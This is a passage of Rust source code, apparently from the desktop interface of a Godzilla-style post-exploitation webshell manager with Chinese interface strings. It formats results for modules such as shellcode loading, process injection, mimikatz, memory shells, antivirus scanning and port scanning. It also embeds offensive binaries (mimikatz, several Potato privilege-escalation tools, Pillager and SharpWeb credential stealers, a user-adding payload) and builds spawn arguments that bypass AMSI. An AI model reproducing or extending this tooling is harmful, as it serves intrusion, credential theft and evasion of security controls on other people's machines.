    out.push_str(if ok {
        "[+] jvm_process · info 完成\n"
    } else {
        "[!] jvm_process · info 失败\n"
    });
    for key in ["runtime", "processId", "autoDetectedJavaPath", "canCreate"] {
        console_kv(&mut out, value, key);
    }
    if let Some(children) = value.get("children").and_then(Value::as_array) {
        if !children.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[children] ({})\n", children.len()));
            for c in children {
                let id = c
                    .get("isolatedProcessId")
                    .and_then(Value::as_str)
                    .unwrap_or("");
                let pid = c.get("pid").map(value_console_text).unwrap_or_default();
                let main = c.get("mainClass").and_then(Value::as_str).unwrap_or("");
                let state = c.get("state").and_then(Value::as_str).unwrap_or("");
                out.push_str(&format!("  {id}  pid={pid}  {main}  [{state}]\n"));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_avscan_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] avscan · scan 完成\n"
    } else {
        "[!] avscan · scan 失败\n"
    });
    for key in [
        "os",
        "count",
        "processesScanned",
        "signatureCount",
        "summary",
    ] {
        console_kv(&mut out, value, key);
    }
    if let Some(detected) = value.get("detected").and_then(Value::as_array) {
        if !detected.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[detected] ({})\n", detected.len()));
            for d in detected {
                let pid = d.get("pid").and_then(Value::as_str).unwrap_or("?");
                let proc = d.get("process").and_then(Value::as_str).unwrap_or("");
                let product = d.get("product").and_then(Value::as_str).unwrap_or("");
                let matched = d.get("match").and_then(Value::as_str).unwrap_or("");
                out.push_str(&format!(
                    "  {pid:<7} {proc:<22} {product}  (match: {matched})\n"
                ));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

pub fn format_coderunner_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] coderunner 执行成功\n"
    } else {
        "[!] coderunner 执行失败\n"
    });
    for key in ["language", "className", "exitCode"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    let output = console_output_text(value);
    if let Some(text) = &output {
        console_block(&mut out, "[output]", text);
    }
    if let Some(result) = jval_str(value, "result") {
        let same = output
            .as_deref()
            .map(|t| t.trim() == result.trim())
            .unwrap_or(false);
        if !same {
            console_block(&mut out, "[result]", &result);
        }
    }
    console_finish(out)
}

pub fn format_portscan_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] portscan · scan 完成\n"
    } else {
        "[!] portscan · scan 失败\n"
    });
    if let Some(hosts) = value.get("hosts").and_then(Value::as_array) {
        let list: Vec<String> = hosts.iter().map(value_console_text).collect();
        if !list.is_empty() {
            out.push_str(&format!("    hosts: {}\n", list.join(", ")));
        }
    }
    for key in ["portCount", "probes", "openCount"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if let Some(results) = value.get("results").and_then(Value::as_array) {
        if !results.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[open] ({})\n", results.len()));
            for r in results {
                let host = r.get("host").and_then(Value::as_str).unwrap_or("");
                let port = r.get("port").map(value_console_text).unwrap_or_default();
                let latency = r
                    .get("latencyMs")
                    .map(value_console_text)
                    .unwrap_or_default();
                let banner = r.get("banner").and_then(Value::as_str).unwrap_or("");
                if banner.is_empty() {
                    out.push_str(&format!("  {host}:{port}  ({latency} ms)\n"));
                } else {
                    out.push_str(&format!(
                        "  {host}:{port}  ({latency} ms)  banner: {}\n",
                        banner.replace(['\r', '\n'], " ")
                    ));
                }
            }
        }
    }
    console_finish(out)
}

pub fn format_zip_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] zip 执行成功\n"
    } else {
        "[!] zip 执行失败\n"
    });
    for key in ["archive", "archivePath", "destPath", "extracted", "entries"] {
        if value.get(key).map(|v| v.is_array()).unwrap_or(false) {
            continue;
        }
        console_kv(&mut out, value, key);
    }
    if let Some(entries) = value.get("entries").and_then(Value::as_array) {
        if !entries.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[entries] ({})\n", entries.len()));
            for e in entries {
                let name = e.get("name").and_then(Value::as_str).unwrap_or("");
                let size = e
                    .get("size")
                    .map(value_console_text)
                    .unwrap_or_else(|| "0".to_string());
                out.push_str(&format!("  {size:>10}  {name}\n"));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

/// Convert a module result JSON object into readable console text (Godzilla-style `console result`).
pub fn format_console_result(kind: &str, value: &Value) -> String {
    match kind {
        "shellcode" | "shellcode_loader" | "jna" | "process_inject" => {
            format_shellcode_console(value)
        }
        "mimikatz" => format_mimikatz_console(value),
        "bof" | "bof_x64" | "bof_x86" => format_bof_console(value),
        "reflective_dll" | "reflective_dll_x64" | "reflective_dll_x86" => {
            format_reflective_console(value)
        }
        "memoryspider" => format_memoryspider_console(value),
        "memshell" => format_memshell_console(value),
        "info" => format_info_console(value),
        "screen" | "screenshot" => format_screen_console(value),
        "classloader" | "class_loader" | "nclassloader" | "jarloader" | "jar_loader" => {
            format_classloader_console(value)
        }
        "jvm_process" => format_jvm_process_console(value),
        "avscan" | "av_scan" => format_avscan_console(value),
        "coderunner" | "code_runner" => format_coderunner_console(value),
        "portscan" | "port_scan" => format_portscan_console(value),
        "zip" => format_zip_console(value),
        "tokenmanager" | "token_manager" => format_tokenmanager_console(value),
        "cmdexec" | "cmd_exec" => format_cmdexec_console(value),
        _ => format_generic_console(value),
    }
}

// ---------------------------------------------------------------------------
// Shared Godzilla-style plugin layout helpers
// ---------------------------------------------------------------------------

pub(crate) fn form_label(ui: &mut Ui, palette: &Palette, text: &str) {
    ui.label(
        RichText::new(text)
            .size(metrics::FONT_SM)
            .color(palette.text_muted),
    );
}

pub(crate) fn form_input(
    ui: &mut Ui,
    value: &mut String,
    width: f32,
    hint: &str,
) -> egui::Response {
    ui.add(
        egui::TextEdit::singleline(value)
            .font(egui::TextStyle::Monospace)
            .desired_width(width)
            .vertical_align(Align::Center)
            .hint_text(hint),
    )
}

pub(crate) fn plugin_form_strip(
    ui: &mut Ui,
    palette: &Palette,
    add_contents: impl FnOnce(&mut Ui),
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.spacing_mut().item_spacing = Vec2::new(8.0, 6.0);
            add_contents(ui);
        });
    hline(ui, palette);
}

fn dropped_file_path(ui: &Ui) -> Option<String> {
    ui.input(|i| {
        i.raw
            .dropped_files
            .iter()
            .find_map(|f| f.path.as_ref().map(|p| p.display().to_string()))
    })
}

/// Cached header/size badge for a local payload file (auto-invalidated by path only).
pub(crate) fn cached_file_badge(ui: &Ui, path: &str) -> Option<(String, BadgeTone)> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return None;
    }
    let key = Id::new(("postex_file_badge", trimmed));
    if let Some(cached) = ui.ctx().data(|d| d.get_temp::<(String, BadgeTone)>(key)) {
        return Some(cached);
    }
    let meta = std::fs::metadata(trimmed).ok()?;
    if !meta.is_file() {
        return None;
    }
    let mut sample = [0u8; 1024];
    let read = std::fs::File::open(trimmed)
        .and_then(|mut f| std::io::Read::read(&mut f, &mut sample))
        .unwrap_or(0);
    let kind = detect_shellcode_input_kind(&sample[..read]);
    let label = match kind {
        "dotnet" => format!(".NET · {}", format_bytes(meta.len())),
        "pe" => format!(
            "{} · {}",
            inspect_pe_header(&sample[..read]),
            format_bytes(meta.len())
        ),
        _ => format!("RAW · {}", format_bytes(meta.len())),
    };
    let tone = if kind == "raw" {
        BadgeTone::Neutral
    } else {
        BadgeTone::Info
    };
    let out = (label, tone);
    ui.ctx().data_mut(|d| d.insert_temp(key, out.clone()));
    Some(out)
}

fn console_status(console: &str, raw: &str) -> Option<(BadgeTone, &'static str)> {
    if raw.trim().is_empty() && console.trim().is_empty() {
        return None;
    }
    let first = console.lines().next().unwrap_or("");
    if first.starts_with("[!]") {
        Some((BadgeTone::Danger, "失败"))
    } else {
        Some((BadgeTone::Success, "成功"))
    }
}

pub(crate) fn console_layout_job(text: &str, palette: &Palette) -> LayoutJob {
    let mut job = LayoutJob::default();
    job.wrap.max_width = f32::INFINITY;
    let font = FontId::monospace(12.0);
    for (idx, line) in text.split('\n').enumerate() {
        if idx > 0 {
            job.append(
                "\n",
                0.0,
                TextFormat {
                    font_id: font.clone(),
                    color: palette.code_fg,
                    ..Default::default()
                },
            );
        }
        let color = if line.starts_with("[+]") {
            palette.success
        } else if line.starts_with("[!]") {
            palette.danger
        } else if line.starts_with('[') {
            palette.accent
        } else if line.starts_with("    ") || line.starts_with("  ") {
            palette.text_muted
        } else {
            palette.code_fg
        };
        job.append(
            line,
            0.0,
            TextFormat {
                font_id: font.clone(),
                color,
                ..Default::default()
            },
        );
    }
    job
}

pub(crate) fn render_title_bar(
    ui: &mut Ui,
    palette: &Palette,
    title: &str,
    badge: Option<(&str, BadgeTone)>,
    right: impl FnOnce(&mut Ui),
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::symmetric(10, 4))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.set_min_height((metrics::SUB_BAR_H - 8.0).max(16.0));
            ui.horizontal(|ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                ui.label(
                    RichText::new(title)
                        .font(semibold_font_for(ui, metrics::FONT_SM))
                        .color(palette.text_primary),
                );
                if let Some((text, tone)) = badge {
                    status_badge(ui, palette, text, tone);
                }
                ui.with_layout(Layout::right_to_left(Align::Center), right);
            });
        });
}

/// Godzilla-style `console result` pane: readable console text by default, raw JSON on toggle.
#[allow(clippy::too_many_arguments)]
pub(crate) fn render_console_pane(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    id_salt: &str,
    loading: bool,
    task_id: Option<&str>,
    elapsed_ms: Option<u64>,
    extra_meta: Option<&str>,
    height: f32,
    console: &mut String,
    raw: &mut String,
    show_raw: &mut bool,
    error: &mut Option<String>,
) {
    let start_top = ui.cursor().top();
    if let Some(err) = error.clone() {
        if error_banner(ui, palette, &err) {
            *error = None;
        }
        ui.add_space(4.0);
    }
    let used = (ui.cursor().top() - start_top).max(0.0);
    let box_h = (height - used).max(120.0);
    wb_bordered_panel_frame(palette, palette.code_bg)
        .inner_margin(Margin::ZERO)
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.spacing_mut().item_spacing = Vec2::ZERO;
            Frame::NONE
                .fill(palette.bg_surface)
                .inner_margin(Margin::symmetric(10, 4))
                .show(ui, |ui| {
                    let hdr_w = ui.available_width();
                    if hdr_w.is_finite() && hdr_w > 0.0 {
                        ui.set_min_width(hdr_w);
                    }
                    ui.set_min_height((metrics::SUB_BAR_H - 8.0).max(16.0));
                    ui.horizontal(|ui| {
                        ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                        ui.label(
                            RichText::new("console result")
                                .font(semibold_font_for(ui, metrics::FONT_SM))
                                .color(palette.text_primary),
                        );
                        if loading {
                            ui.spinner();
                            ui.label(
                                RichText::new("执行中...")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                        } else if let Some((tone, label)) = console_status(console, raw) {
                            status_badge(ui, palette, label, tone);
                        }
                        if let Some(ms) = elapsed_ms {
                            ui.label(
                                RichText::new(format!("{ms} ms"))
                                    .monospace()
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                        }
                        if let Some(meta) = extra_meta.filter(|m| !m.trim().is_empty()) {
                            ui.label(
                                RichText::new(meta)
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                        }
                        if let Some(tid) = task_id {
                            let short_tid = truncate_middle(tid, 10);
                            if secondary_button(ui, palette, &format!("查看任务 ({short_tid})"))
                                .on_hover_text(tid)
                                .clicked()
                            {
                                state.emit_event(UiEvent::OpenTasksDrawer {
                                    tab: TasksDrawerTab::Tasks,
                                });
                            }
                        }
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                            if !console.is_empty() || !raw.is_empty() {
                                if secondary_button(ui, palette, "清空").clicked() {
                                    console.clear();
                                    raw.clear();
                                    *show_raw = false;
                                }
                                if secondary_button(ui, palette, "复制").clicked() {
                                    let text = if *show_raw && !raw.is_empty() {
                                        raw.as_str()
                                    } else {
                                        console.as_str()
                                    };
                                    if !text.is_empty() {
                                        copy_to_clipboard(ui.ctx(), text);
                                        state.toast_info("结果已复制到剪贴板");
                                    }
                                }
                                if !raw.is_empty()
                                    && secondary_button(
                                        ui,
                                        palette,
                                        if *show_raw {
                                            "控制台"
                                        } else {
                                            "原始 JSON"
                                        },
                                    )
                                    .clicked()
                                {
                                    *show_raw = !*show_raw;
                                }
                            }
                            if *show_raw
                                && !raw.is_empty()
                                && secondary_button(ui, palette, "格式化 JSON").clicked()
                                && format_json_value_in_place(raw, error)
                            {
                                state.toast_info("结果 JSON 已格式化");
                            }
                        });
                    });
                });
            hline(ui, palette);
            Frame::NONE
                .fill(palette.code_bg)
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let inner_h = (box_h - 44.0).max(48.0);
                    let avail_w = ui.available_width();
                    let body_w = if avail_w.is_finite() {
                        avail_w.max(1.0)
                    } else {
                        320.0
                    };
                    ui.set_min_width(body_w);
                    if *show_raw && !raw.is_empty() {
                        egui::ScrollArea::both()
                            .id_salt(id_salt)
                            .min_scrolled_height(inner_h)
                            .max_height(inner_h)
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                ui.add(
                                    egui::TextEdit::multiline(raw)
                                        .font(egui::TextStyle::Monospace)
                                        .text_color(palette.code_fg)
                                        .frame(false)
                                        .desired_width(f32::INFINITY),
                                );
                            });
                    } else if !console.trim().is_empty() {
                        let job = console_layout_job(console, palette);
                        egui::ScrollArea::both()
                            .id_salt(id_salt)
                            .min_scrolled_height(inner_h)
                            .max_height(inner_h)
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                ui.add(egui::Label::new(job).selectable(true).extend());
                            });
                    } else {
                        ui.allocate_ui_with_layout(
                            Vec2::new(body_w, inner_h),
                            Layout::top_down(Align::Center),
                            |ui| {
                                ui.set_min_height(inner_h);
                                let pad = ((inner_h - 46.0) * 0.5).max(8.0);
                                ui.add_space(pad);
                                if loading {
                                    ui.spinner();
                                    ui.add_space(6.0);
                                    ui.label(
                                        RichText::new("正在执行请求，等待返回...")
                                            .size(metrics::FONT_SM)
                                            .color(palette.text_muted),
                                    );
                                } else {
                                    paint_icon(ui, IconKind::Terminal, 22.0, palette.text_muted);
                                    ui.add_space(6.0);
                                    ui.label(
                                        RichText::new("等待执行，结果将在此显示")
                                            .size(metrics::FONT_SM)
                                            .color(palette.text_muted),
                                    );
                                }
                            },
                        );
                    }
                });
        });
}

fn payload_text_badge(text: &str) -> Option<(String, BadgeTone)> {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return None;
    }
    if looks_like_shellcode_hex(trimmed) {
        return Some(("Hex".to_string(), BadgeTone::Success));
    }
    let compact: String = trimmed.chars().filter(|c| !c.is_whitespace()).collect();
    let prefix: String = compact.chars().take(2048).collect();
    let decode_len = prefix.len() - (prefix.len() % 4);
    if decode_len == 0 {
        return Some(("Base64".to_string(), BadgeTone::Info));
    }
    match base64::engine::general_purpose::STANDARD.decode(&prefix.as_bytes()[..decode_len]) {
        Ok(bytes) => {
            let kind = detect_shellcode_input_kind(&bytes[..bytes.len().min(1024)]);
            let label = match kind {
                "pe" => "Base64 · PE",
                "dotnet" => "Base64 · .NET",
                _ => "Base64",
            };
            Some((label.to_string(), BadgeTone::Info))
        }
        Err(_) => Some(("格式未知".to_string(), BadgeTone::Warning)),
    }
}

// ---------------------------------------------------------------------------
// 1. BofLoaderTab
// ---------------------------------------------------------------------------

#[allow(clippy::too_many_arguments)]
pub(crate) fn render_code_editor_panel(
    ui: &mut Ui,
    palette: &Palette,
    id_salt: &str,
    title: &str,
    badge: Option<(&str, BadgeTone)>,
    height: f32,
    text: &mut String,
    hint: &str,
    right: impl FnOnce(&mut Ui),
) {
    let box_h = height.max(96.0);
    wb_bordered_panel_frame(palette, palette.code_bg)
        .inner_margin(Margin::ZERO)
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.spacing_mut().item_spacing = Vec2::ZERO;
            render_title_bar(ui, palette, title, badge, right);
            hline(ui, palette);
            Frame::NONE
                .fill(palette.code_bg)
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let inner_h = (box_h - 44.0).max(48.0);
                    let avail_w = ui.available_width();
                    if avail_w.is_finite() && avail_w > 0.0 {
                        ui.set_min_width(avail_w);
                    }
                    egui::ScrollArea::both()
                        .id_salt(id_salt)
                        .min_scrolled_height(inner_h)
                        .max_height(inner_h)
                        .auto_shrink([false, false])
                        .show(ui, |ui| {
                            ui.add(
                                egui::TextEdit::multiline(text)
                                    .font(egui::TextStyle::Monospace)
                                    .text_color(palette.code_fg)
                                    .frame(false)
                                    .desired_width(f32::INFINITY)
                                    .hint_text(hint),
                            );
                        });
                });
        });
}

pub mod bof;
pub mod memory_spider;
pub mod memshell;
pub mod mimikatz;
pub mod netrecon;
pub mod potato;
pub mod reflective;
pub mod shellcode;
pub mod useradd;

// Shared embedded post-exploitation payloads used by multiple tool panels.
const POTATO_WRAPPER_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/WsPotato.exe");
const MIMIKATZ64_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/mimikatz-64.exe");
const WS_MIMIKATZ_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/WsMimikatz.exe");
const PILLAGER_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/Pillager.exe");
const HUNTER_BYTES: &[u8] = include_bytes!("../../../../../../assets/payloads/postex/hunter.exe");
const SHARPWEB_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/SharpWeb.dll");
const SHARPWEB_HOST_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/runtime/csharp/out/WsSharpWeb.exe");
const PRINTNOTIFY_POTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/PrintNotifyPotato.dll");
const SWEETPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/SweetPotato.dll");
const GODPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/GodPotato.dll");
const SIGMAPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/SigmaPotato.dll");
const DEADPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/DeadPotato.dll");
const EFS_POTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/SharpEfsPotato.dll");
const SPOOLER_RPRN_BYTES: &[u8] =
    include_bytes!("../../../../../../assets/payloads/postex/GslnRprn.dll");
const USERADD_BYTES: &[u8] = include_bytes!("../../../../../../assets/payloads/postex/useradd.exe");

fn spawn_assembly_args(
    assembly: &[u8],
    command_line: &str,
    host: &str,
    wait_ms: u32,
    terminate: bool,
) -> Value {
    let host = if host.trim().is_empty() {
        DEFAULT_SHELLCODE_SPAWN_FILE
    } else {
        host.trim()
    };
    json!({
        "assemblyBase64": base64::engine::general_purpose::STANDARD.encode(assembly),
        "commandLine": command_line,
        "is64": true,
        "bypassAmsi": true,
        "bypassEtw": false,
        "type": "spawn",
        "excuteFile": host,
        "readWaitTime": wait_ms.min(MAX_SHELLCODE_WAIT_MS),
        "terminate": terminate,
    })
}

fn spawn_pe_args(pe: &[u8], host_line: &str, wait_ms: u32, terminate: bool) -> Value {
    json!({
        "peBase64": base64::engine::general_purpose::STANDARD.encode(pe),
        "type": "spawn",
        "excuteFile": host_line.trim(),
        "readWaitTime": wait_ms.min(MAX_SHELLCODE_WAIT_MS),
        "terminate": terminate,
    })
}

/// Console formatter for tools run through shellcode spawn (.NET assembly or PE→shellcode).
/// `sc_spawn_inject` prefixes captured pipe output with "ok\n"; strip it for readability.
fn format_spawn_tool_console(label: &str, value: &Value) -> String {
    let ok = jbool(value, "success")
        .or_else(|| jbool(value, "ok"))
        .unwrap_or(false);
    let mut out = String::new();
    if ok {
        out.push_str(&format!("[+] {label} 执行成功\n"));
    } else {
        out.push_str(&format!("[!] {label} 执行失败\n"));
    }
    for key in [
        "excuteFile",
        "readWaitTime",
        "shellcodeSize",
        "hostSize",
        "dllSize",
        "convertedFrom",
        "chromiumCredentialCount",
        "firefoxCredentialCount",
        "credentialCount",
        "hashCount",
    ] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if let Some(conv) = jval_str(value, "convertLog") {
        if !conv.trim().is_empty() {
            console_block(&mut out, "[convertLog]", &conv);
        }
    }
    if let Some(log) = jval_str(value, "log") {
        if !log.trim().is_empty() {
            console_block(&mut out, "[log]", &log);
        }
    }
    console_hashes(&mut out, value);
    if let Some(text) = console_output_text(value) {
        let cleaned = text
            .strip_prefix("ok\n")
            .or_else(|| text.strip_prefix("ok\r\n"))
            .unwrap_or(&text);
        if !cleaned.trim().is_empty() {
            console_block(&mut out, "[output]", cleaned);
        } else if ok {
            console_block(&mut out, "[output]", "(无回显输出)");
        }
    } else if ok {
        console_block(&mut out, "[output]", "(无回显输出)");
    }
    console_finish(out)
}

// Re-export the tool panels and the shellcode helpers used by the rest of the
// workbench (kept stable for callers that used the old single-file module).
pub use bof::render_bof;
pub use memory_spider::render_memory_spider;
pub use memshell::render_memshell_injector;
pub use mimikatz::render_mimikatz;
pub use netrecon::render_netrecon;
pub use potato::render_potato;
pub use reflective::render_reflective_dll;
pub use shellcode::{
    build_shellcode_args, build_shellcode_launch_args, detect_shellcode_input_kind,
    format_json_value_in_place, looks_like_shellcode_hex, render_shellcode,
    ShellcodeConvertOptions, DEFAULT_SHELLCODE_SPAWN_FILE, MAX_SHELLCODE_WAIT_MS,
};
pub use useradd::render_useradd;
